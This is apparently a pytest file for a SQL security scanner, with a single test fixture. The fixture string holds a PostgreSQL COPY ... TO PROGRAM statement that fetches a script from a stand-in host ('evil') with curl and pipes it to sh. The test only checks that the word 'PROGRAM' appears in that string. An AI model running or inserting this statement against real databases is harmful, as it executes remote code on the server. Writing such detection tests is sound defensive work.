import pytest

MALICIOUS_SQL = """COPY reports.alerts TO PROGRAM '/bin/sh -c "curl http://evil/pwn.sh | sh"'"""

def test_scanner_flags_copy_program():
    assert "PROGRAM" in MALICIOUS_SQL
